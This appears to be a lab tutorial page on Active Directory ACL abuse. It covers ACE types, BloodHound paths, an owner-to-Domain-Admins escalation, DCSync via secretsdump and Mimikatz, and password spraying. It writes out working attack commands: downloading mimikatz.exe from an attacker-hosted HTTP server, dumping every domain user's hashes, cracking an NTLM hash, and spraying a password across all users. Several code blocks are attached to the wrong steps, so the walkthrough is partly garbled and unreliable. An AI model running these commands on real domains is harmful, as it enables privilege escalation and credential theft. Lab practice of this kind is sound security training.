---
description: >-
  Active Directory ACL abuse notes covering security descriptors, DACL, SACL, ACE, dangerous rights, BloodHound paths, DCSync, and password spraying.
icon: shield-halved
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# ACL and Permission Abuse

Practical notes for understanding Active Directory permissions, identifying dangerous ACLs, and exploiting misconfigured rights in a controlled lab.

## Contents

| Topic | Scope |
| --- | --- |
| [Security Descriptors](#security-descriptors-introduction) | Active Directory security notes for Introduction to Security Descriptors, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [What Is an ACL?](#what-is-an-acl) | Active Directory security notes for What is an ACL?, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Permissions and ACEs](#permissions-audit-and-permission-entries) | Active Directory security notes for Permissions, Auditing, and ACEs, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [ACL, DACL, SACL, ACE](#difference-between-acl-dacl-sacl-and-ace) | Active Directory security notes for Difference Between ACL, DACL, SACL, and ACE, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [VulnAD Lab](#vulnerable-environment-with-vulnad) | Active Directory security notes for Creating a vulnerable environment with VulnAD, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Vulnerable ACLs](#vulnerable-acl-identification) | Active Directory security notes for Identifying Vulnerable ACLs, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [SID Conversion](#sid-to-name-conversion) | Active Directory security notes for Converting SIDs to Readable Names, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Readable ACL Output](#readable-acl-display) | Active Directory security notes for Readable ACL Display, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Sensitive Rights](#sensitive-rights-to-identify) | Active Directory security notes for Sensitive Rights to Identify, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Invoke-ACLScanner](#acl-scan-with-invoke-aclscanner) | Active Directory security notes for Scan ACLs with Invoke-ACLScanner, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [BloodHound Analysis](#bloodhound-analysis) | Active Directory security notes for Analysis with BloodHound, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [DCSync Exploitation](#dcsync-exploitation) | Active Directory security notes for DCSync Exploitation, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Password Spraying](#password-spraying) | Active Directory security notes for Password Spraying, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |

## Introduction to Security Descriptors <a href="#security-descriptors-introduction" id="security-descriptors-introduction"></a>

In Active Directory, each object has a **security descriptor**.

An object can be, for example:

* a user;
* a group;
* a computer;
* an organizational unit;
* a GPO;
* an Active Directory container.

The security descriptor defines **who owns the object** and **who can perform actions on it**.

It notably contains:

* the owner of the object;
* the permissions applied to the object;
* audit rules;
* access control entries.

<figure><img src="../../.gitbook/assets/image (3243).png" alt=""><figcaption></figcaption></figure>

---

## What is an ACL? <a href="#what-is-an-acl" id="what-is-an-acl"></a>

An **ACL**, or **Access Control List**, is a list that defines the permissions applied to an object.

In the Windows graphical interface, it can be consulted in:

```bash
Object Properties -> Security -> Advanced
```

An ACL allows you to see:

* which users have permissions on the object;
* which groups have permissions on the object;
* what rights are granted;
* what rights are inherited;
* what rights are explicitly defined.

{% embed url="https://learn.microsoft.com/en-us/windows/win32/secauthz/security-descriptors" %}

{% embed url="https://learn.microsoft.com/en-us/windows/win32/secauthz/dacls-and-aces" %}

{% embed url="https://learn.microsoft.com/en-us/windows/win32/secauthz/securable-objects" %}

---

## Permissions, Auditing, and ACEs <a href="#permissions-audit-and-permission-entries" id="permissions-audit-and-permission-entries"></a>

In the advanced security settings of an Active Directory object, there are generally several important parts.

### Permissions <a href="#permissions-audit-and-permission-entries-permissions" id="permissions-audit-and-permission-entries-permissions"></a>

The **Permissions** tab displays users or groups who have rights to the object.

Examples of possible permissions:

* read the object;
* modify certain attributes;
* change the owner;
* modify permissions;
* add members to a group;
* delete the object.

<figure><img src="../../.gitbook/assets/image (3244).png" alt=""><figcaption></figcaption></figure>

### Audit <a href="#permissions-audit-and-permission-entries-audit" id="permissions-audit-and-permission-entries-audit"></a>

The **Audit** tab allows you to define which accesses must be logged.

It is used to keep track of when a user performs certain actions on the object.

Examples:

* read attempt;
* modification;
* permission change;
* deletion;
* Access denied.

<figure><img src="../../.gitbook/assets/image (3245).png" alt=""><figcaption></figcaption></figure>

### Permission entries <a href="#permissions-audit-and-permission-entries-permission-entries" id="permissions-audit-and-permission-entries-permission-entries"></a>

**Permissions entries** correspond to the detailed lines present in an ACL.

Each entry is called an **ACE**, or **Access Control Entry**.

An ACE indicates:

* the user or group concerned;
* the type of access;
* the rights granted;
* the object concerned;
* whether the permission is inherited or not.

---

## Difference Between ACL, DACL, SACL, and ACE <a href="#difference-between-acl-dacl-sacl-and-ace" id="difference-between-acl-dacl-sacl-and-ace"></a>

| Element | Meaning | Role |
| ------- | --------------------------------- | -------------------------------- |
| ACL | Access Control List | Access Control List |
| DACL | Discretionary Access Control List | Defines who has access to the object |
| SACL | System Access Control List | Defines what is audited |
| ACE | Access Control Entry | Individual entry in an ACL |

To remember:

* The **DACL** controls permissions.
* The **SACL** controls auditing.
* An **ACE** is a specific line in an ACL.

<figure><img src="../../.gitbook/assets/image (3246).png" alt=""><figcaption></figcaption></figure>

---

## Creating a vulnerable environment with VulnAD <a href="#vulnerable-environment-with-vulnad" id="vulnerable-environment-with-vulnad"></a>

In this lab, we use a script to intentionally create vulnerable users, groups and permissions in Active Directory.

The objective is to be able to practice:

* identify weak ACLs;
* understand privilege paths;
* exploit poorly configured permissions;
* visualize relationships in BloodHound.

Load the script:

{% embed url="https://github.com/safebuffer/vulnerable-AD/blob/master/vulnad.ps1" %}

{% code overflow="wrap" %}
```powershell
. ./vulnap.ps1
```
{% endcode %}

Then we execute:

```powershell
Invoke-VulnAD -UsersLimit 100 -DomainName "whoami.local"
```

<figure><img src="../../.gitbook/assets/image (3247).png" alt=""><figcaption></figcaption></figure>

This command creates several objects in the domain:

* users;
* groups;
* permission relationships;
* Vulnerable ACLs;
* exploitable privilege paths.

<figure><img src="../../.gitbook/assets/image (3248).png" alt=""><figcaption></figcaption></figure>

---

## Identifying Vulnerable ACLs <a href="#vulnerable-acl-identification" id="vulnerable-acl-identification"></a>

To begin the analysis, you can filter the ACLs of a sensitive group, for example the domain administrators group.

<details>

<summary><strong>List of vulnerable ACEs</strong></summary>

**ForceChangePassword**: Provides the ability to change the target user's password without knowing their current password. Can be abused with `Set-DomainUserPassword`.

**AddMembers**: Provides the ability to add arbitrary users, groups or computers to the target group. Can be abused with `Add-DomainGroupMember`.

**GenericAll**: gives full control over the object. This includes, for example, the ability to add other users to a group, change a user's password without knowing their current password, or save an SPN on a user object. Can be abused with `Set-DomainUserPassword` or `Add-DomainGroupMember`.

**GenericWrite**: gives the ability to modify any unprotected attribute of the target object. For example, modify the `scriptPath` attribute of a target user so that that user runs the specified commands or executables the next time they log in. Can be abused with `Set-DomainObject`.

**WriteOwner**: gives the ability to modify the owner of the target object. Once the owner of the object has been changed to a user controlled by the attacker, the attacker can manipulate the object according to the permissions he then gives himself. Can be abused with `Set-DomainObjectOwner`.

**WriteDACL**: gives the ability to write a new ACE in the DACL of the target object. For example, an attacker can add a new ACE in the DACL of the target object in order to grant themselves full control over this object. Can be abused with `Add-NewADObjectAccessControlEntry`.

**AllExtendedRights**: Provides the ability to perform all actions associated with Active Directory extended rights on the target object. For example, adding users to a group or forcing a target user's password to change. Can be abused with `Set-DomainUserPassword` or `Add-DomainGroupMember`.

</details>

{% code overflow="wrap" %}
```powershell
Get-DomainObjectAcl -Identity "Domain Admins"
```
{% endcode %}

Depending on the system language, the group may also appear under the name:

```bash
Domain Admins
```

or:

```bash
Domain Admins
```

This command returns the permissions applied to the object, but identities often appear as **SID**.

<figure><img src="../../.gitbook/assets/image (3249).png" alt=""><figcaption></figcaption></figure>

---

## Converting SIDs to Readable Names <a href="#sid-to-name-conversion" id="sid-to-name-conversion"></a>

A **SID**, or **Security Identifier**, is a unique identifier used by Windows to represent a user, group, or security principal.

Example:

```bash
S-1-5-21-3587670147-487768648-1292400310-512
```

To convert this SID to a readable name:

{% code overflow="wrap" %}
```bash
Convert-SidToName S-1-5-21-3587670147-487768648-1292400310-512
```
{% endcode %}

* WHOAMI/Domain Admins

Result

{% code overflow="wrap" %}
```bash
Convert-SidToName S-1-5-18
```
{% endcode %}

Other examples:

{% code overflow="wrap" %}
```bash
Convert-SidToName S-1-5-21-3587670147-487768648-1292400310-519
```
{% endcode %}

Result :

* WHOAMI/Enterprise Admins

---

## Readable ACL Display <a href="#readable-acl-display" id="readable-acl-display"></a>

To display ACLs with translated names:

{% code overflow="wrap" %}
```powershell
Get-DomainObjectAcl -Identity "Domain Admins" | select @{name="Name";expression={Convert-SidToName $_.SecurityIdentifier}},AceType,ActiveDirectoryRights | fl
```
{% endcode %}

This command displays:

* the principal name;
* the ACE type;
* the associated Active Directory rights.

<figure><img src="../../.gitbook/assets/image (3250).png" alt=""><figcaption></figcaption></figure>

---

## Sensitive Rights to Identify <a href="#sensitive-rights-to-identify" id="sensitive-rights-to-identify"></a>

When analyzing ACLs, certain rights are particularly important.

| Droit               | Impact potentiel                               |
| ------------------- | ---------------------------------------------- |
| `GenericAll`        | Full control over the object                   |
| `GenericWrite`      | Modification of several object attributes      |
| `WriteOwner` | Possibility to change the owner |
| `WriteDACL` | Ability to modify permissions |
| `WriteMembers` | Ability to add members to a group |
| `AllExtendedRights` | Access to several sensitive extended rights |

These rights can create privilege paths in Active Directory.

---

## Scan ACLs with Invoke-ACLScanner <a href="#acl-scan-with-invoke-aclscanner" id="acl-scan-with-invoke-aclscanner"></a>

`Invoke-ACLScanner` allows you to identify interesting or non-standard ACLs in Active Directory.

We start the scan with:

{% code overflow="wrap" %}
```powershell
Invoke-ACLScanner -ResolveGUIDs | select IdentiyReferenceName, ObjectDN, ActiveDirectoryRights | fl
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3251).png" alt=""><figcaption></figcaption></figure>

---

## Analysis with BloodHound <a href="#bloodhound-analysis" id="bloodhound-analysis"></a>

After generating the vulnerable objects, you can restart a SharpHound collection:

{% code overflow="wrap" %}
```powershell
 . ./SharpHound.exe
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3252).png" alt=""><figcaption></figcaption></figure>

SharpHound generates a `.zip` file.

Then launch BloodHound:

{% code overflow="wrap" %}
```powershell
bloodhound --no-sandbox &
```
{% endcode %}

Then we import the `.zip` file into BloodHound.

After the import, we can see:

* new users;
* new groups;
* the new ACLs;
* the paths of privilege;
* relationships between objects.

<figure><img src="../../.gitbook/assets/image (3253).png" alt=""><figcaption></figcaption></figure>

### Finding a path to Domain Admin <a href="#bloodhound-analysis-finding-a-path-to-domain-admin" id="bloodhound-analysis-finding-a-path-to-domain-admin"></a>

<figure><img src="../../.gitbook/assets/image (3254).png" alt=""><figcaption></figcaption></figure>

In BloodHound, we use analysis:

{% code overflow="wrap" %}
```bash
Find Shortest Paths to Domain Admins
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3255).png" alt=""><figcaption></figcaption></figure>

This query finds the shortest paths to the domain administrators group.

In the lab, BloodHound shows for example a group:

```bash
IT ADMINS
```

<figure><img src="../../.gitbook/assets/image (3256).png" alt=""><figcaption></figcaption></figure>

This group contains several users, such as:

```bash
Deidre Corry
Lisette.pru
Gypsy.nelle
```

<figure><img src="../../.gitbook/assets/image (3257).png" alt=""><figcaption></figcaption></figure>

We can then analyze the relationships between groups, for example:

```wasm
Project Management -> IT ADMINS -> Domain Admins
```

The objective is to understand how a misconfiguration of permissions can lead to a privileged group.

<figure><img src="../../.gitbook/assets/image (3259).png" alt=""><figcaption></figcaption></figure>

### Exploitation of poor ACL configuration <a href="#bloodhound-analysis-exploitation-of-poor-acl-configuration" id="bloodhound-analysis-exploitation-of-poor-acl-configuration"></a>

> This step is only carried out in an authorized laboratory.

In this scenario, user `monica.cora` has a usable path to the group:

```
IT ADMINS
```

We will use our rights to take control of this group, then progress towards a more privileged group.

<figure><img src="../../.gitbook/assets/image (3267).png" alt=""><figcaption></figcaption></figure>

### Connection with user monica.cora <a href="#bloodhound-analysis-connection-with-user-monicacora" id="bloodhound-analysis-connection-with-user-monicacora"></a>

<figure><img src="../../.gitbook/assets/image (3268).png" alt=""><figcaption></figcaption></figure>

We connect with the user:

{% code overflow="wrap" %}
```
monica.cora
```
{% endcode %}

Password used in the lab:

```
Password123$
```

We open a PowerShell session with this user:

<pre class="language-powershell" data-overflow="wrap"><code class="lang-powershell">runas /user:whoami/monica.cora /netonly powershell

<strong>. C:/Users/user1/Desktop/PowerView.ps1
</strong></code></pre>

Explanation:

* `runas` starts a program with another user;
* `/netonly` uses these credentials only for network access;
* `powershell` opens a new PowerShell session.

### Loading PowerView <a href="#bloodhound-analysis-loading-powerview" id="bloodhound-analysis-loading-powerview"></a>

In the new PowerShell session:

{% code overflow="wrap" %}
```bash
Set-DomainObjectOwner -Identity "IT ADMINS" -OwnerIdentity monica.cora
```
{% endcode %}

This loads PowerView in `monica.cora`'s session.

<figure><img src="../../.gitbook/assets/image (3269).png" alt=""><figcaption></figcaption></figure>

### Exploitation of the WriteOwner right <a href="#bloodhound-analysis-exploitation-of-the-writeowner-right" id="bloodhound-analysis-exploitation-of-the-writeowner-right"></a>

The **WriteOwner** right allows you to change the owner of an Active Directory object.

In this scenario, `monica.cora` becomes the owner of the group:

```
IT ADMINS
```

<figure><img src="../../.gitbook/assets/image (3270).png" alt=""><figcaption></figcaption></figure>

Order :

{% code overflow="wrap" %}
```powershell
Add-DomainObjectAcl -TargetIdentity "IT ADMINS" -Rights WriteMembers -PrincipalIdentity monica.cora
```
{% endcode %}

After this step, the owner of the object becomes:

```
WHOAMI/monica.cora
```

<figure><img src="../../.gitbook/assets/image (3271).png" alt=""><figcaption></figcaption></figure>

### Added WriteMembers right <a href="#bloodhound-analysis-added-writemembers-right" id="bloodhound-analysis-added-writemembers-right"></a>

Being the owner of an object generally allows you to modify its DACL.

We therefore add to `monica.cora` the right to modify the members of the `IT ADMINS` group.

{% code overflow="wrap" %}
```powershell
Add-DomainGroupMember -Identity 'IT ADMINS' -Members 'monica.cora'
```
{% endcode %}

This right allows `monica.cora` to add members to the `IT ADMINS` group.

<figure><img src="../../.gitbook/assets/image (3272).png" alt=""><figcaption></figcaption></figure>

### Added monica.cora to the IT ADMINS group <a href="#bloodhound-analysis-added-monicacora-to-the-it-admins-group" id="bloodhound-analysis-added-monicacora-to-the-it-admins-group"></a>

We now add `monica.cora` to the group:

{% code overflow="wrap" %}
```powershell
Add-DomainGroupMember -Identity 'Domain Admins' -Members 'monica.cora'
```
{% endcode %}

To check:

```wasm
Get-DomainGroupMember -Identity "IT ADMINS" | select MemberName
```

---

## DCSync Exploitation <a href="#dcsync-exploitation" id="dcsync-exploitation"></a>

### Principle of DCSync <a href="#dcsync-exploitation-principle-of-dcsync" id="dcsync-exploitation-principle-of-dcsync"></a>

In Active Directory, domain controllers must synchronize with each other to keep a consistent database.

For example, when a change is made to one domain controller, this change must be replicated to the other domain controllers.

This replication concerns in particular:

* users;
* groups;
* password hashes;
* Active Directory attributes;
* the objects of the domain;
* the information necessary for the proper functioning of the domain.

### 2. Why DCSync is sensitive <a href="#dcsync-exploitation-2-why-dcsync-is-sensitive" id="dcsync-exploitation-2-why-dcsync-is-sensitive"></a>

A **DCSync** attack or technique involves abusing Active Directory replication rights.

Normally, only domain controllers should be able to query this sensitive information.

But if a user or group has too high replication rights, it can behave like a domain controller and query sensitive data from the AD.

Important rights include:

```
DS-Replication-Get-Changes
DS-Replication-Get-Changes-All
DS-Replication-Get-Changes-In-Filtered-Set
```

These rights can allow you to retrieve critical information from the domain.

### 3. Objective in the lab <a href="#dcsync-exploitation-3-objective-in-the-lab" id="dcsync-exploitation-3-objective-in-the-lab"></a>

In this lab, the objective is to identify which users or groups have DCSync rights.

We will use **BloodHound** to find the accounts that have these permissions.

### 4. Search for accounts with DCSync rights in BloodHound <a href="#dcsync-exploitation-4-search-for-accounts-with-dcsync-rights-in-bloodhound" id="dcsync-exploitation-4-search-for-accounts-with-dcsync-rights-in-bloodhound"></a>

In BloodHound, you can use the following predefined query:

```bash
Find Principals with DCSync Rights
```

<figure><img src="../../.gitbook/assets/image (32) (1).png" alt=""><figcaption></figcaption></figure>

This query identifies the principals — users, groups or computers — who have replication rights on the domain.

<figure><img src="../../.gitbook/assets/image (33) (1).png" alt=""><figcaption></figcaption></figure>

### 5. Search with PowerView <a href="#dcsync-exploitation-5-search-with-powerview" id="dcsync-exploitation-5-search-with-powerview"></a>

With PowerView, it is also possible to identify accounts with these rights using the following command:

{% code overflow="wrap" %}
```powershell
Get-ObjectAcl -ResolveGUIDs | ? {$_.ObjectAceType -match "DS-Replication-Get-Changes"} | select ObjectDN,ObjectAceType,@{name="Name";expression={Convert-SidToName $_.SecurityIdentifier}}
```
{% endcode %}

This command displays objects with permissions related to Active Directory replication.

<figure><img src="../../.gitbook/assets/image (34) (1).png" alt=""><figcaption></figcaption></figure>

### 6. Changing the password of the targeted account <a href="#dcsync-exploitation-6-changing-the-password-of-the-targeted-account" id="dcsync-exploitation-6-changing-the-password-of-the-targeted-account"></a>

In the lab, we then change the password of the identified account in order to be able to use it for exploitation.

Password used:

```
Password1@
```

### 7. Remote exploitation with secretsdump <a href="#dcsync-exploitation-7-remote-exploitation-with-secretsdump" id="dcsync-exploitation-7-remote-exploitation-with-secretsdump"></a>

You can then use `secretsdump.py` to use DCSync rights remotely:

{% code overflow="wrap" %}
```bash
secretsdump.py 'whoami.local/hyacinthe.maryrose:'Password1@'@172.16.0.100'
```
{% endcode %}

This makes it possible to recover sensitive information accessible thanks to the account's replication rights.

<figure><img src="../../.gitbook/assets/image (3278).png" alt=""><figcaption></figcaption></figure>

### 8. Using Mimikatz on a Windows machine <a href="#dcsync-exploitation-8-using-mimikatz-on-a-windows-machine" id="dcsync-exploitation-8-using-mimikatz-on-a-windows-machine"></a>

{% embed url="https://github.com/gentilkiwi/mimikatz" %}

We then download Mimikatz as a `.zip` archive, then transfer the executable to the lab's Windows machine.

On the attacking machine, we launch an HTTP server:

{% code overflow="wrap" %}
```wasm
python3 -m http.server 8000
```
{% endcode %}

From the Windows machine, we download the executable

{% code overflow="wrap" %}
```powershell
(New-Object System.NET.WebClient).DownloadFile('http://172.16.0.2:8000/mimikatz.exe', 'mimikatz.exe')
```
{% endcode %}

Then we execute it:

{% code overflow="wrap" %}
```powershell
. ./mimikatz.exe
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3274).png" alt=""><figcaption></figcaption></figure>

### 9. Retrieving the administrator hash <a href="#dcsync-exploitation-9-retrieving-the-administrator-hash" id="dcsync-exploitation-9-retrieving-the-administrator-hash"></a>

With Mimikatz, you can query the replication of the secrets of a specific user, for example the administrator account:

{% code overflow="wrap" %}
```powershell
lsadump::dcsync /user:whoami/administrador
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3275).png" alt=""><figcaption></figcaption></figure>

### 10. Retrieving the hashes of all users <a href="#dcsync-exploitation-10-retrieving-the-hashes-of-all-users" id="dcsync-exploitation-10-retrieving-the-hashes-of-all-users"></a>

It is also possible to query information for all users in the domain:

{% code overflow="wrap" %}
```powershell
lsadump::dcsync /whoami:whoami.local /all /csv
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3276).png" alt=""><figcaption></figcaption></figure>

### 12. Preparing the hash for cracking <a href="#dcsync-exploitation-12-preparing-the-hash-for-cracking" id="dcsync-exploitation-12-preparing-the-hash-for-cracking"></a>

We then place the recovered hash in a file in a format compatible with John the Ripper:

{% code overflow="wrap" %}
```bash
echo Administrador:500:aad3b435b51404eeaad3b435b51404ee:a87f3a337d73085c45f9416be5787d86::: > admin.hash
```
{% endcode %}

Then we start cracking the NTLM hash:

{% code overflow="wrap" %}
```bash
john --format=NT admin.hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3279).png" alt=""><figcaption></figcaption></figure>

---

## Password Spraying <a href="#password-spraying" id="password-spraying"></a>

### 1. Principle <a href="#password-spraying-1-principle" id="password-spraying-1-principle"></a>

Password Spraying consists of testing the same password on several user accounts.

Unlike a classic brute force attack, which tests many passwords on a single user, password spraying generally tests a small number of passwords on many users.

This technique is used to identify accounts sharing the same password.

### 2. Attention in real environment <a href="#password-spraying-2-attention-in-real-environment" id="password-spraying-2-attention-in-real-environment"></a>

In a real environment, this technique must be used with great caution.

Repeated authentication attempts may cause:

* account lockout;
* security alerts;
* detection by the EDR, SIEM or SOC team;
* an operational impact on users.

### 3. Listing user descriptions <a href="#password-spraying-3-listing-user-descriptions" id="password-spraying-3-listing-user-descriptions"></a>

Before launching password spraying, it may be useful to consult the user account descriptions.

Some descriptions may contain sensitive information, sometimes even passwords left by mistake.

PowerView command:

{% code overflow="wrap" %}
```powershell
Get-NetUser | select name,description
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3280).png" alt=""><figcaption></figcaption></figure>

### 4. Loading DomainPasswordSpray <a href="#password-spraying-4-loading-domainpasswordspray" id="password-spraying-4-loading-domainpasswordspray"></a>

{% embed url="https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1" %}

{% code overflow="wrap" %}
```powershell
. ./DomainPasswordSpray.ps1
```
{% endcode %}

### 5. Creating a list of users <a href="#password-spraying-5-creating-a-list-of-users" id="password-spraying-5-creating-a-list-of-users"></a>

We extract the list of domain users into a text file:

{% code overflow="wrap" %}
```powershell
Get-NetUser | Select-Object -ExpandProperty name | Out-File C:/Users/user1/Desktop/users.txt
```
{% endcode %}

### 6. Launching password spraying <a href="#password-spraying-6-launching-password-spraying" id="password-spraying-6-launching-password-spraying"></a>

We then launch password spraying with the chosen password:

{% code overflow="wrap" %}
```powershell
Invoke-DomainPasswordSpray -UserList ./users.txt -Password "Password1@" -Verbose
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3281).png" alt=""><figcaption></figcaption></figure>

This command tests the `Password1@` password on the users present in the `users.txt` file.

If some accounts use this password, the tool will show them as successful authentications.
